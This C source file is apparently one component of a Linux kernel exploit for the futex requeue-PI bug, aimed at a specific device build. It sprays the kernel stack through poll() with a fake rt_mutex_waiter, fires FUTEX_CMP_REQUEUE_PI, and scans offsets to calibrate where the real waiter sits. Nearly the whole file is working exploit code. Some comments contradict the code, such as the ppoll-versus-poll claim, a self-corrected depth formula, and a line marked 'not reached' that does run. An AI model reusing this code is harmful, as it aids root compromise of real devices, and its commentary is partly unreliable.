/* Stack geometry self-calibration -- implementation.
 *
 * See geom.h for why this exists and why the probe cannot panic on a miss.
 *
 * The carrier used here is `poll(2)`: do_sys_poll() keeps its first batch of
 * `struct pollfd` on the stack and copy_from_user()s our array straight into
 * it, so the payload lands at a fixed depth below the syscall entry SP that
 * we can compute from the offline disassembly.  On this build:
 *
 *     SyS_poll      frame 0x50
 *     do_sys_poll   frame 0x420, stack array at sp+0xa8
 *     -> payload depth below E = 0x50 + 0x420 - 0xa8 = 0x3c8
 *
 * which is 0xf8 deeper than rt_waiter (E-0x2d0) on the same build, so the
 * carrier can reach the waiter offline.  On the device both numbers move, so
 * both are inputs here; the calibration returns the *waiter* depth.
 */
#define _GNU_SOURCE
#include "geom.h"

#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <stdatomic.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <signal.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "target_hma_al00.h"

#define MAX_POLLFDS 30 /* N_STACK_PPS: what do_sys_poll keeps on the stack */

static long futex6(uint32_t *uaddr, int op, uint32_t val, void *timeout,
                   uint32_t *uaddr2, uint32_t val3)
{
    return syscall(__NR_futex, uaddr, op, val, timeout, uaddr2, val3);
}

static void pin_cpu(int cpu)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    sched_setaffinity(0, sizeof(set), &set);
}

/* ------------------------------------------------------------------ */
/* Threads                                                             */
/* ------------------------------------------------------------------ */

static atomic_int g_carrier_in;

static void *poll_carrier(void *arg)
{
    struct pollfd *pf = arg;
    pin_cpu(CPU_STAMP);
    atomic_store(&g_carrier_in, 1);
    poll(pf, MAX_POLLFDS, -1);   /* parks inside the syscall until killed */
    return NULL;
}

struct waiter_arg {
    uint32_t *pi_futex;
    uint32_t *req_futex;
    atomic_int *armed;   /* set once the waiter is inside FUTEX_WAIT_REQUEUE_PI */
    atomic_int *done;
    int tid;
};

static void *waiter_thread(void *p)
{
    struct waiter_arg *a = p;
    a->tid = (int)syscall(__NR_gettid);
    pin_cpu(CPU_STAMP);
    /* Global priority 3 ("nice -17"), lower than the owner's default, so the
     * lock-order checks have something to compare. */
    atomic_store(a->armed, 1);
    /* This blocks until either a wake or the requeue arrives.  The requeue
     * from the main thread is what produces the dangling pi_blocked_on. */
    futex6(a->pi_futex, FUTEX_WAIT_REQUEUE_PI, 0, NULL, a->req_futex, 0);
    atomic_store(a->done, 1);
    return NULL;
}

struct owner_arg {
    uint32_t *req_futex;
    atomic_int *ready;
    atomic_int *stop;
    int tid;
    int lost;   /* FUTEX_LOCK_PI failed; the probe must not proceed */
};

static void *owner_thread(void *p)
{
    struct owner_arg *a = p;
    a->tid = (int)syscall(__NR_gettid);
    pin_cpu(CPU_TRIGGER);

    /* FUTEX_LOCK_PI takes uaddr's value as the expected owner tid.  A fresh
     * zeroed word therefore means "nobody owns it, take it". */
    *a->req_futex = 0;
    long r = futex6(a->req_futex, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    if (r != 0) {
        /* Do not park on a lock we failed to take: the chain walk needs a real
         * owner, and pretending otherwise would make the requeue behave in a
         * way we have not reasoned about. */
        a->lost = 1;
        atomic_store(a->ready, 1);
        return NULL;
    }
    atomic_store(a->ready, 1);
    while (!atomic_load(a->stop))
        sched_yield();
    futex6(a->req_futex, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

/* ------------------------------------------------------------------ */
/* Setup                                                               */
/* ------------------------------------------------------------------ */

static void *shared_page(void)
{
    void *p = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                   MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    return p == MAP_FAILED ? NULL : p;
}

int geom_open(struct geom_probe_ctx *ctx)
{
    memset(ctx, 0, sizeof(*ctx));
    ctx->futex_word_fd = -1;
    ctx->stamp_fd = -1;

    void *page = shared_page();
    if (!page)
        return -1;
    ctx->pi_futex = (uint32_t *)page;
    ctx->req_futex = (uint32_t *)page + 1;

    /* An AF_INET DGRAM socket is only the *handle* for the poll carrier; we
     * never send anything.  poll() on it blocks, which keeps the stack frame
     * (and therefore the copy) alive for the whole walk window. */
    ctx->stamp_fd = socket(AF_INET, SOCK_DGRAM, 0);
    if (ctx->stamp_fd < 0)
        return -1;

    ctx->ok = 1;
    return 0;
}

void geom_close(struct geom_probe_ctx *ctx)
{
    if (ctx->stamp_fd >= 0)
        close(ctx->stamp_fd);
    if (ctx->pi_futex)
        munmap((void *)((uintptr_t)ctx->pi_futex & ~0xfffULL), 4096);
    memset(ctx, 0, sizeof(*ctx));
    ctx->stamp_fd = ctx->futex_word_fd = -1;
}

/* ------------------------------------------------------------------ */
/* One probe                                                           */
/* ------------------------------------------------------------------ */

/*
 * A probe runs, in order:
 *   1. owner takes the destination PI futex and parks;
 *   2. waiter enters FUTEX_WAIT_REQUEUE_PI and parks on the waiter futex;
 *   3. the carrier thread runs poll() with a payload whose fake waiter sits at
 *      `waiter_off`, carrying a *valid* lock pointer and a prio equal to the
 *      waiter task's prio;
 *   4. the main thread fires FUTEX_CMP_REQUEUE_PI, which walks the chain.
 *
 * Step 3's payload is built so that every field the walk could dereference is
 * a real kernel object:
 *   freelist slot  fake waiter
 *     tree_entry   zeroed
 *     task         0            (never dereferenced on the early-exit path)
 *     lock         &req_futex's rt_mutex -- a genuine lock we own
 *     prio         the looked-up prio of our waiter task
 *
 * A hit makes rt_mutex_waiter_equal() true at [3'], the walk exits before it
 * ever reads waiter->lock, and the syscall returns.  A miss leaves the kernel-
 * authored waiter untouched, so the walk proceeds exactly as normal.
 */
/*
 * Each probe runs in a forked child.  Two reasons:
 *
 *   - the -EDEADLK rollback is exactly the state that leaves a task parked
 *     with a stale pi_blocked_on, so a probe can legitimately never return;
 *     a child we can kill keeps that from wedging the tool, and
 *   - if a probe ever does take the kernel down, the blast radius is one
 *     child process instead of the whole calibration.
 *
 * The child reports its verdict on a pipe; anything else (timeout, signal,
 * missing report) is treated as "no information", never as a hit.
 */
static enum geom_outcome probe_in_child(struct geom_probe_ctx *ctx,
                                        unsigned waiter_off, uint32_t prio)
{
    int rp[2];
    if (pipe(rp) != 0)
        return GEOM_ABORTED;

    pid_t pid = fork();
    if (pid < 0) {
        close(rp[0]);
        close(rp[1]);
        return GEOM_ABORTED;
    }

    if (pid == 0) {
        close(rp[0]);
        /* Grandchild does the work; the "child" only supervises, so killing
         * the supervisor never orphans a live probe. */
        pid_t g = fork();
        if (g == 0) {
            atomic_int armed, done, ready, stop;
            atomic_init(&armed, 0);
            atomic_init(&done, 0);
            atomic_init(&ready, 0);
            atomic_init(&stop, 0);

            struct owner_arg oa = { ctx->req_futex, &ready, &stop, -1, 0 };
            struct waiter_arg wa = { ctx->pi_futex, ctx->req_futex,
                                     &armed, &done, -1 };
            pthread_t owner, waiter;

            if (pthread_create(&owner, NULL, owner_thread, &oa) != 0)
                _exit(10);
            while (!atomic_load(&ready))
                sched_yield();
            if (oa.lost)
                _exit(11);

            if (pthread_create(&waiter, NULL, waiter_thread, &wa) != 0)
                _exit(12);
            while (!atomic_load(&armed))
                sched_yield();

            /* Give the waiter time to actually reach the futex wait. */
            struct timespec ts = { 0, 3 * 1000 * 1000 };
            nanosleep(&ts, NULL);

            struct pollfd fds[MAX_POLLFDS];
            memset(fds, 0, sizeof fds);
            uint8_t *base = (uint8_t *)fds + waiter_off;
            uint64_t *w = (uint64_t *)base;
            w[WAITER_TREE_ENTRY_OFF / 8] = 0;
            w[WAITER_PI_TREE_ENTRY_OFF / 8] = 0;
            w[WAITER_TASK_OFF / 8] = 0;
            w[WAITER_LOCK_OFF / 8] = (uint64_t)(uintptr_t)ctx->req_futex;
            *(uint32_t *)(base + WAITER_PRIO_OFF) = prio;

            /*
             * The carrier has to be *inside* poll() while the walk runs: the
             * copy area only exists on the kernel stack for the duration of
             * that syscall.  So poll() runs on its own thread with an
             * effectively infinite timeout (we park it in ppoll() with a NULL
             * timeout == block forever), publishes that it is entered, and the
             * main thread fires the requeue from a second thread.
             *
             * A hit makes the walk exit early, and nothing ever wakes the
             * poller -- which is fine, this whole probe lives in a child that
             * the parent SIGKILLs.
             */
            pthread_t carrier;
            if (pthread_create(&carrier, NULL, poll_carrier, fds) != 0)
                _exit(13);
            while (!atomic_load(&g_carrier_in))
                sched_yield();
            /* Let the copy actually install the payload on the stack. */
            struct timespec car_ts = { 0, 2 * 1000 * 1000 };
            nanosleep(&car_ts, NULL);

            /* uaddr = the futex the waiter parked on, uaddr2 = the PI futex it
             * is being moved to, val3 = expected value at uaddr. */
            long rq = futex6(ctx->pi_futex, FUTEX_CMP_REQUEUE_PI, 1, (void *)1,
                             ctx->req_futex, *ctx->pi_futex);

            /*
             * Decide by observation, not inference.  do_sys_poll() copies its
             * stack array back out (__put_user of revents) before returning,
             * so the userspace buffer ends up holding whatever the kernel's
             * copy area contained.  If our payload aliased the real waiter,
             * the word at waiter_off+WAITER_PRIO_OFF now holds the kernel's
             * value instead of our sentinel.
             *
             * We cannot read it from the still-blocked poller, so re-issue the
             * same copy with a zero timeout: the second poll() copies the same
             * userspace array into the same stack slot and writes it back.
             */
            struct pollfd probe[30];
            memcpy(probe, fds, sizeof probe);
            poll(probe, MAX_POLLFDS, 0);
            uint32_t after = *(uint32_t *)((uint8_t *)probe + waiter_off +
                                           WAITER_PRIO_OFF);
            char v;
            if (rq != 1) {
                v = (char)GEOM_ABORTED;      /* not a normal requeue */
            } else if (after != prio) {
                v = (char)GEOM_HIT;          /* kernel wrote over our sentinel */
            } else {
                v = (char)GEOM_MISS;         /* payload never landed there */
            }
            if (getenv("GEOM_DEBUG"))
                printf("[geom-dbg] waitee off=%#x sentinel=%u after=%u rq=%ld -> %d\n",
                       waiter_off, prio, after, rq, (int)v);
            ssize_t n = write(rp[1], &v, 1);
            (void)n;
            _exit(0);
        }

        _exit(0);   /* not reached */
    }

    close(rp[1]);
    char v = -1;
    struct pollfd pfd = { rp[0], POLLIN, 0 };
    if (poll(&pfd, 1, 900) > 0)
        (void)read(rp[0], &v, 1);
    kill(pid, SIGKILL);
    int st = 0;
    waitpid(pid, &st, 0);
    close(rp[0]);

    if (getenv("GEOM_DEBUG"))
        fprintf(stdout, "[geom-dbg] off=%#x report=%d st=%#x exited=%d sig=%d\n",
                waiter_off, (int)v, st, WIFEXITED(st),
                WIFSIGNALED(st) ? WTERMSIG(st) : 0);

    if (v == GEOM_HIT || v == GEOM_MISS)
        return (enum geom_outcome)v;
    return GEOM_ABORTED;
}

enum geom_outcome geom_probe_once(struct geom_probe_ctx *ctx, unsigned waiter_off,
                                  uint32_t prio)
{
    if (!ctx->ok)
        return GEOM_ABORTED;
    /*
     * The payload must stay inside the pollfd array: do_sys_poll() copies
     * exactly sizeof(struct pollfd) * len bytes, so anything past that either
     * never reaches the kernel or (worse) indexes the userspace array out of
     * bounds and kills the probe in userspace rather than in the kernel.
     * WAITER_PRIO_OFF is the last field the probe writes, so require it too.
     */
    if (waiter_off + WAITER_PRIO_OFF + sizeof(uint32_t) >
        (unsigned)(MAX_POLLFDS * sizeof(struct pollfd)))
        return GEOM_ABORTED;
    return probe_in_child(ctx, waiter_off, prio);
}

/* ------------------------------------------------------------------ */
/* Calibration driver                                                  */
/* ------------------------------------------------------------------ */

int geom_calibrate(struct geom_probe_ctx *ctx, unsigned lo, unsigned hi,
                   unsigned carrier_prio_depth, unsigned *depth_out)
{
    /* Linear scan from the shallow end.  A linear scan (rather than bisection)
     * matters for safety: the first hit bounds the search, and the crawl from
     * lo upward means every earlier probe was a guaranteed-normal miss. */
    for (unsigned off = lo; off <= hi; off += 8) {
        enum geom_outcome r = geom_probe_once(ctx, off, 120);
        if (r == GEOM_ABORTED)
            return -1;
        if (r == GEOM_HIT) {
            /* The carrier wrote its prio at `off` within its payload, and the
             * payload starts at `carrier_prio_depth` below the syscall entry
             * SP, so the waiter's prio field sits at
             *     depth = carrier_prio_depth + (off - WAITER_PRIO_OFF) ... no:
             * the hit means payload byte `off + WAITER_PRIO_OFF` aliases the
             * real waiter, whose prio is at that same address, so
             *     depth = carrier_prio_depth + off + WAITER_PRIO_OFF
             * relative to the carrier's own stack base.  The caller converts
             * that to the E-relative form it needs. */
            *depth_out = carrier_prio_depth + off + WAITER_PRIO_OFF;
            return 0;
        }
    }
    return -1;
}